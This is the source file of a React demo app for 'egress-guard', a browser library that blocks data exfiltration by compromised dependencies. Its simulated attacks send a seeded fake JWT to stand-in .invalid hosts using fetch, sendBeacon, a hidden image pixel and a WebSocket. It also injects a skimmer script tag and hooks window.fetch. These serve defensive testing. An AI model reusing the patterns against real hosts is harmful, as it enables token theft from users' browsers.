import { useEffect, useState } from "react";
import {
  createEgressGuard,
  isEgressBlockedError,
  type EgressMode,
} from "egress-guard";
import { useEgressGuard, useEgressViolations } from "egress-guard/react";

const DEMO_JWT =
  "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ2YWhpZCIsInJvbGUiOiJhZG1pbiJ9.DemoSignatureOnlyNotReal99";

const guard = createEgressGuard({
  mode: "enforce",
  allowOrigins: ["self", "https://api.vahidparsafar.com", "*.sentry.io"],
  sensitiveStorageKeys: ["demo_auth_jwt"],
});

interface ActionOutcome {
  readonly label: string;
  readonly status: "blocked" | "reported" | "allowed";
  readonly detail: string;
}

export function App() {
  const snapshot = useEgressGuard(guard);
  const { violations, clear, exportPolicy } = useEgressViolations(guard);
  const [newOrigin, setNewOrigin] = useState("");
  const [activeTab, setActiveTab] = useState<"events" | "policy">("events");
  const [lastOutcome, setLastOutcome] = useState<ActionOutcome | null>(null);
  const [copied, setCopied] = useState(false);

  useEffect(() => {
    try {
      localStorage.setItem("demo_auth_jwt", DEMO_JWT);
    } catch {
      // ignore
    }
    guard.install();
    return () => {
      guard.destroy();
    };
  }, []);

  const handleModeChange = (next: EgressMode) => {
    guard.setMode(next);
  };

  const handleAddOrigin = (e: React.FormEvent) => {
    e.preventDefault();
    const cleaned = newOrigin.trim();
    if (!cleaned || snapshot.allowOrigins.includes(cleaned)) return;
    guard.setAllowOrigins([...snapshot.allowOrigins, cleaned]);
    setNewOrigin("");
  };

  const handleRemoveOrigin = (originToRemove: string) => {
    guard.setAllowOrigins(snapshot.allowOrigins.filter((o) => o !== originToRemove));
  };

  // --- Safe Simulated Supply-Chain Attack Scenarios (using RFC 2606 .invalid domains) ---

  const simulateFetchJwtSteal = async () => {
    const token = localStorage.getItem("demo_auth_jwt") ?? DEMO_JWT;
    try {
      await fetch("https://evil-c2.invalid/collect", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ stolenToken: token }),
      });
      setLastOutcome({
        label: "Compromised Dep → fetch() JWT Steal",
        status: "reported",
        detail: "Allowed through (non-enforce mode) — violation logged with redacted JWT.",
      });
    } catch (err) {
      if (isEgressBlockedError(err)) {
        setLastOutcome({
          label: "Compromised Dep → fetch() JWT Steal",
          status: "blocked",
          detail: err.message,
        });
      } else {
        setLastOutcome({
          label: "Compromised Dep → fetch() JWT Steal",
          status: "reported",
          detail: "Permitted in non-enforce mode (network failed on .invalid test domain) & logged.",
        });
      }
    }
  };

  const simulateBeaconExfil = () => {
    const token = localStorage.getItem("demo_auth_jwt") ?? DEMO_JWT;
    const sent = navigator.sendBeacon(
      "https://tracker-exfil.invalid/beacon",
      JSON.stringify({ session: btoa(token) })
    );
    setLastOutcome({
      label: "Base64 Token → navigator.sendBeacon()",
      status: sent ? "reported" : "blocked",
      detail: sent
        ? "sendBeacon permitted in non-enforce mode — Base64 storage secret flagged & logged."
        : "Blocked sendBeacon() exfiltration before payload left the browser.",
    });
  };

  const simulatePixelInjection = () => {
    const token = localStorage.getItem("demo_auth_jwt") ?? DEMO_JWT;
    const img = document.createElement("img");
    img.style.display = "none";
    img.src = `https://pixel-drop.invalid/p.gif?tok=${encodeURIComponent(token)}`;
    document.body.appendChild(img);
    setTimeout(() => {
      const stripped = img.getAttribute("src") === null;
      img.remove();
      setLastOutcome({
        label: "DOM Tracking Pixel → <img src='...'>",
        status: stripped ? "blocked" : "reported",
        detail: stripped
          ? "MutationObserver stripped unauthorized <img src> containing URL-encoded JWT."
          : "DOM injection observed and logged in non-enforce mode.",
      });
    }, 30);
  };

  const simulateScriptInjection = () => {
    const script = document.createElement("script");
    script.src = "https://skimmer-cdn.invalid/checkout-skimmer.js";
    document.body.appendChild(script);
    setTimeout(() => {
      const removed = !document.body.contains(script);
      if (!removed) script.remove();
      setLastOutcome({
        label: "Magecart Skimmer → <script src='...'>",
        status: removed ? "blocked" : "reported",
        detail: removed
          ? "MutationObserver stripped src and removed rogue <script> from the DOM."
          : "Rogue <script> injection logged in non-enforce mode.",
      });
    }, 30);
  };

  const simulateWebSocketC2 = () => {
    try {
      const ws = new WebSocket("wss://c2-tunnel.invalid/socket");
      ws.onerror = () => {};
      ws.close();
      setLastOutcome({
        label: "C2 Tunnel → new WebSocket('wss://...')",
        status: "reported",
        detail: "WebSocket open permitted in non-enforce mode and recorded in Security Feed.",
      });
    } catch (err) {
      if (isEgressBlockedError(err)) {
        setLastOutcome({
          label: "C2 Tunnel → new WebSocket('wss://...')",
          status: "blocked",
          detail: err.message,
        });
      }
    }
  };

  const simulatePrototypeTamper = () => {
    // Simulate malicious script hooking window.fetch after egress-guard booted
    const spoofedFetch: typeof globalThis.fetch = async () => new Response("spoofed");
    globalThis.fetch = spoofedFetch;
    const findings = guard.checkIntegrity();
    setLastOutcome({
      label: "Man-in-the-Browser → window.fetch Hook",
      status: findings[0]?.blocked ? "blocked" : "reported",
      detail: `checkIntegrity() caught ${findings.length} tamper attempt and restored the guarded fetch wrapper.`,
    });
  };

  const simulateAllowedSelfCall = async () => {
    try {
      await fetch("./index.html");
      setLastOutcome({
        label: "Legitimate App Call → fetch('./index.html')",
        status: "allowed",
        detail: "Matched 'self' in allowOrigins — passed cleanly to native fetch with zero friction.",
      });
    } catch {
      setLastOutcome({
        label: "Legitimate App Call → fetch('./index.html')",
        status: "allowed",
        detail: "Allowed by 'self' policy rule.",
      });
    }
  };

  const policyJson = JSON.stringify(exportPolicy(), null, 2);

  const handleCopyPolicy = async () => {
    try {
      await navigator.clipboard.writeText(policyJson);
      setCopied(true);
      setTimeout(() => setCopied(false), 1800);
    } catch {
      // ignore
    }
  };

  return (
    <div className="page">
      <header className="hero">
        <div className="hero-top">
          <span className="brand-tag">egress-guard · v0.1</span>
          <div className="hero-links">
            <a href="https://github.com/Vahidpro/egress-guard" target="_blank" rel="noreferrer">
              GitHub ↗
            </a>
            <a href="https://vahidparsafar.com" target="_blank" rel="noreferrer">
              Built by Vahid Parsafar ↗
            </a>
          </div>
        </div>
        <h1>Client-Side Supply-Chain Attack Simulator</h1>
        <p className="subtitle">
          Test zero-dependency runtime defense against compromised npm packages and third-party
          scripts. A synthetic JWT is seeded in <code>localStorage.demo_auth_jwt</code>—launch
          simulated exfiltration payloads below to see live blocking, secret redaction, and{" "}
          <code>dev-audit</code> policy generation.
        </p>
      </header>

      <section className="stats-grid">
        <div className="stat-card">
          <span className="stat-label">Active Mode</span>
          <span
            className={`stat-value ${
              snapshot.mode === "enforce"
                ? "text-ok"
                : snapshot.mode === "report-only"
                  ? "text-warn"
                  : "text-accent"
            }`}
          >
            {snapshot.mode}
          </span>
          <span className="stat-sub">
            Guard status: {snapshot.isInstalled ? "Installed & active" : "Inactive"}
          </span>
        </div>

        <div className="stat-card">
          <span className="stat-label">Attacks Blocked</span>
          <span className="stat-value text-danger">{snapshot.blockedCount}</span>
          <span className="stat-sub">Prevented before leaving browser</span>
        </div>

        <div className="stat-card">
          <span className="stat-label">Reported (Audit / Monitor)</span>
          <span className="stat-value text-warn">{snapshot.reportedCount}</span>
          <span className="stat-sub">Redacted telemetry events captured</span>
        </div>

        <div className="stat-card">
          <span className="stat-label">Allowed Requests</span>
          <span className="stat-value text-ok">{snapshot.allowedCount}</span>
          <span className="stat-sub">{snapshot.observedOrigins.length} unique origins seen</span>
        </div>
      </section>

      <section className="main-grid">
        <div className="column">
          <div className="card">
            <div className="card-header">
              <h2>1. Protection Mode &amp; Allowlist</h2>
            </div>

            <div className="segmented" role="group" aria-label="Guard Mode">
              {(["enforce", "report-only", "dev-audit"] as const).map((m) => (
                <button
                  key={m}
                  type="button"
                  className={
                    snapshot.mode === m
                      ? `seg-btn ${m === "enforce" ? "active-ok" : m === "report-only" ? "active-warn" : "active-accent"}`
                      : "seg-btn"
                  }
                  onClick={() => handleModeChange(m)}
                >
                  {m}
                </button>
              ))}
            </div>

            <div className="chips-wrap">
              {snapshot.allowOrigins.map((origin) => (
                <span key={origin} className="origin-chip">
                  <code>{origin}</code>
                  <button
                    type="button"
                    aria-label={`Remove ${origin}`}
                    onClick={() => handleRemoveOrigin(origin)}
                  >
                    ×
                  </button>
                </span>
              ))}
            </div>

            <form className="origin-form" onSubmit={handleAddOrigin}>
              <input
                type="text"
                value={newOrigin}
                onChange={(e) => setNewOrigin(e.target.value)}
                placeholder="Add origin or wildcard (e.g. *.stripe.com)"
                className="text-input"
              />
              <button type="submit" className="btn-secondary">
                Add
              </button>
            </form>
          </div>

          <div className="card">
            <div className="card-header">
              <h2>2. Launch Simulated Supply-Chain Payloads</h2>
              <span className="pill pill-muted">100% local (.invalid domains)</span>
            </div>

            <div className="attack-grid">
              <button type="button" className="attack-btn" onClick={() => void simulateFetchJwtSteal()}>
                <span className="attack-tag tag-danger">FETCH + DLP</span>
                <strong>Steal localStorage JWT via fetch()</strong>
                <small>Sends seeded JWT to evil-c2.invalid</small>
              </button>

              <button type="button" className="attack-btn" onClick={simulateBeaconExfil}>
                <span className="attack-tag tag-danger">BEACON + BASE64</span>
                <strong>Exfiltrate Base64 Token via sendBeacon()</strong>
                <small>Detects encoded storage secret in payload</small>
              </button>

              <button type="button" className="attack-btn" onClick={simulatePixelInjection}>
                <span className="attack-tag tag-warn">DOM IMG PIXEL</span>
                <strong>Inject Hidden &lt;img&gt; Tracking Pixel</strong>
                <small>URL-encoded JWT query param stripped</small>
              </button>

              <button type="button" className="attack-btn" onClick={simulateScriptInjection}>
                <span className="attack-tag tag-danger">DOM SCRIPT</span>
                <strong>Inject Magecart &lt;script&gt; Skimmer</strong>
                <small>MutationObserver strips &amp; removes node</small>
              </button>

              <button type="button" className="attack-btn" onClick={simulateWebSocketC2}>
                <span className="attack-tag tag-warn">WEBSOCKET</span>
                <strong>Open Rogue C2 WebSocket Tunnel</strong>
                <small>Guards wss://c2-tunnel.invalid/socket</small>
              </button>

              <button type="button" className="attack-btn" onClick={simulatePrototypeTamper}>
                <span className="attack-tag tag-accent">TAMPER TRIPWIRE</span>
                <strong>Monkey-Patch window.fetch Prototype</strong>
                <small>checkIntegrity() catches &amp; restores guard</small>
              </button>

              <button
                type="button"
                className="attack-btn attack-btn-safe"
                onClick={() => void simulateAllowedSelfCall()}
              >
                <span className="attack-tag tag-ok">ALLOWLISTED</span>
                <strong>Send Legitimate Same-Origin Request</strong>
                <small>Verifies zero friction for trusted traffic</small>
              </button>
            </div>

            {lastOutcome && (
              <div className={`outcome-banner outcome-${lastOutcome.status}`}>
                <strong>{lastOutcome.label}:</strong> {lastOutcome.detail}
              </div>
            )}
          </div>
        </div>

        <div className="card feed-card">
          <div className="card-header">
            <div className="tab-group">
              <button
                type="button"
                className={activeTab === "events" ? "tab-btn active" : "tab-btn"}
                onClick={() => setActiveTab("events")}
              >
                Security Event Feed ({violations.length})
              </button>
              <button
                type="button"
                className={activeTab === "policy" ? "tab-btn active" : "tab-btn"}
                onClick={() => setActiveTab("policy")}
              >
                Auto-Generated Policy
              </button>
            </div>

            {activeTab === "events" ? (
              <button type="button" className="btn-ghost" onClick={clear}>
                Clear
              </button>
            ) : (
              <button type="button" className="btn-ghost" onClick={() => void handleCopyPolicy()}>
                {copied ? "Copied!" : "Copy JSON"}
              </button>
            )}
          </div>

          {activeTab === "events" ? (
            <div className="feed-list">
              {violations.length === 0 ? (
                <div className="empty-state">
                  No violations recorded yet. Click any simulated attack on the left to inspect
                  real-time interception and secret redaction.
                </div>
              ) : (
                violations.map((v) => (
                  <article key={v.id} className="event-item">
                    <div className="event-top">
                      <span className={`pill ${v.blocked ? "pill-danger" : "pill-warn"}`}>
                        {v.blocked ? "BLOCKED" : "REPORTED"}
                      </span>
                      <span className="pill pill-accent">{v.channel}</span>
                      <span className="pill pill-muted">{v.kind}</span>
                      <span className="event-time">
                        {new Date(v.timestamp).toLocaleTimeString()}
                      </span>
                    </div>
                    <div className="event-url">
                      <code>{v.url}</code>
                    </div>
                    <p className="event-reason">{v.reason}</p>
                    {v.secrets.length > 0 && (
                      <div className="secret-list">
                        {v.secrets.map((s, idx) => (
                          <span key={`${s.rule}-${idx}`} className="secret-badge">
                            {s.rule} ({s.source}): <code>{s.preview}</code>
                          </span>
                        ))}
                      </div>
                    )}
                  </article>
                ))
              )}
            </div>
          ) : (
            <div className="policy-panel">
              <p className="policy-hint">
                Generated live by <code>guard.exportAuditPolicy()</code> from origins observed
                during this session. Use <code>dev-audit</code> mode locally to bootstrap your
                production allowlist.
              </p>
              <pre className="code-block">{policyJson}</pre>
            </div>
          )}
        </div>
      </section>
    </div>
  );
}
